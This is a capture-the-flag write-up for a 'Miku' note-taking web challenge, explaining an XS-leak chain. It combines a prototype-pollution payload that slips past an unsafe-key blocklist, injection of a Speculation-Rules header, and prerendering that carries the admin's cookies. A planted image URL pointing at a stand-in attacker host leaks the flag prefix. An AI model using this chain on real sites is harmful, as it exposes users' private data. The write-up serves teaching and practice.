# Kawaii Notes

Kawaii notes was a full sourced XS leak challenge that I made for niteCTF 2026, in this AI age its rare to see a mid level fully sourced challenged so I wanted to see if I can make one challenge like that or not. XS leak was the shi until last year but these days AI/Harness seem to get the challenge quite easily. In my testing the challenge was solved by Deepseek in an hour but for most of the players it took less time than that. Anyways here's The solution/walkthrough for it.

## Description

My hb made a miku note taker but something feels wrong

## The challenge and solution path
The website is a "Miku" styled note taking app with a report button at the bottom pointing to the endpoint `/report`

![alt text](image.png)

We can add Notes and view em at `/notes`

![alt text](image-1.png)

### Oracle

`GET /search?q=<prefix>` runs a prefix match over the user's notes(`content.startsWith(prefix)` in `db.js`). A match returns 200 and renders results, a miss returns 404. For the admin, a prefix of the flag matches, so the status code leaks one character of progress at a time.

### Gadget

`views/search.ejs` renders this only when there are results and `view.coverUrl`
is set:

```html
<img data-cover="<%= view.coverUrl %>" referrerpolicy="unsafe-url" ...>
```

The tag has `data-cover`, not `src`, so it does not fetch anything on its own.`public/js/app.js` is the thing that does it:

```js
if (document.prerendering) {
  document.querySelectorAll('[data-cover]').forEach(el => { el.src = el.dataset.cover; });
}
```

`src` is only copied from `data-cover` while the page is being prerendered. So
the image fires only if: the prefix matched (results exist), `coverUrl` is set,
and the page is loaded as a prerender. The `referrerpolicy="unsafe-url"` sends
the full `/search?q=<prefix>` URL as the `Referer`, which is how we recover the
matched character on our side.



###   prototype pollution 
`PATCH /note/:id/settings` passes the JSON body to `validateSettings` in
`utils/merge.js`. There exists a blocklist asw

```js
const UNSAFE_KEYS = ['__proto__', 'constructor', 'prototype', 'toString', 'valueOf', 'hasOwnProperty'];
...
if (UNSAFE_KEYS.includes(parts[0])) continue;
if (parts.some(p => p === '__proto__')) continue;
```

`__proto__` is blocked everywhere, but `constructor` and `prototype` are only
blocked at `parts[0]`

```js
if (val !== null && typeof val === 'object' && !Array.isArray(val) && key in target) {
  reconcile(target[key], val);
}
```

Fresh notes have `settings.display`, so the payload:

```json
{"display.constructor.prototype.coverUrl": "http://attacker/leak"}
```

recurses `display`  then `constructor` (inherited from `Object.prototype`, not blocked) then `prototype` (own property of `Object`) and writes `coverUrl` onto `Object.prototype`. After this, every `Object.assign({}, ...)`
result carries `coverUrl`, including the search view for the admin.



### Admin cookie 
Cookies are `SameSite=Lax`, so a plain cross-site `fetch` or `<img>` will not carry the admin session. A prerender counts as a top-level navigation, so it
does carry Lax cookies.

Two things enable the prerender:

- `applyParams` in `middleware/headers.js` reflects `?sr=` into a `Speculation-Rules` response header as long as it starts with `"`.
- `GET /api/view-hints?q=X` returns a valid speculation-rules document that prerenders `/search?q=X`.

So a request to `/api/x?sr="view-hints?q=<guess>"` returns a `Speculation-Rules: "view-hints?q=<guess>"` header. The browser resolves `view-hints` against `/api/`, fetches the rules from `/api/view-hints?q=<guess>`,
and prerenders `/search?q=<guess>` with the admin's cookies.


## The chain

1. Register, create a note (it gets the default `settings.display`), then `PATCH /note/<id>/settings` with `{"display.constructor.prototype.coverUrl": "http://URL_controlled_by_u/leak"}`.
2. Host a page that opens `TARGET/api/x?sr="view-hints?q=<guess>"` 
3. Submit that page URL to `/report`. The bot opens it and, for each matching guess, prerenders `/search` the image hits our server with the matched prefix in the `Referer`.
4. Advance the prefix on each hit until we get the whole flag. 

Expected flag - nite{l0l\_dynamic\_part}


Will make better in-depth writeup and a blog post soon. Thank you for trying this challenge.

